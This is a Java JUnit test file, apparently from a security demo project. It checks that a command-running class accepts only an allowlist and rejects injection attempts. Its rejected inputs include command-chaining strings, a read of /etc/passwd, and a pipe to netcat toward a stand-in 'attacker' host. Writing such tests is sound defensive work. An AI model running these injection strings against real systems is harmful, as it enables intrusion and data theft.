package com.checkmarx.demo;

import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertNotNull;

import jakarta.servlet.http.HttpServletRequest;
import java.lang.reflect.Proxy;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

class UnsafeCommandInjectedTest {

    private static HttpServletRequest requestWithCommand(String command) {
        return (HttpServletRequest) Proxy.newProxyInstance(
                HttpServletRequest.class.getClassLoader(),
                new Class<?>[] {HttpServletRequest.class},
                (proxy, method, args) ->
                        "getParameter".equals(method.getName()) && "command".equals(args[0]) ? command : null);
    }

    @ParameterizedTest
    @ValueSource(strings = {"date", "whoami", "uname"})
    void allowedCommandsAreLaunched(String command) throws Exception {
        Process process = new UnsafeCommandInjected().run(requestWithCommand(command));
        assertNotNull(process);
        process.destroy();
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "date; id",
            "whoami && cat /etc/passwd",
            "uname | nc attacker 4444",
            "$(id)",
            "`id`",
            "date\nid",
            "DATE",
            "ls",
            "/bin/sh -c id",
            ""})
    void injectedOrUnsupportedCommandsAreRejected(String command) {
        assertThrows(IllegalArgumentException.class,
                () -> new UnsafeCommandInjected().run(requestWithCommand(command)));
    }

    @Test
    void missingCommandIsRejected() {
        assertThrows(IllegalArgumentException.class,
                () -> new UnsafeCommandInjected().run(requestWithCommand(null)));
    }
}
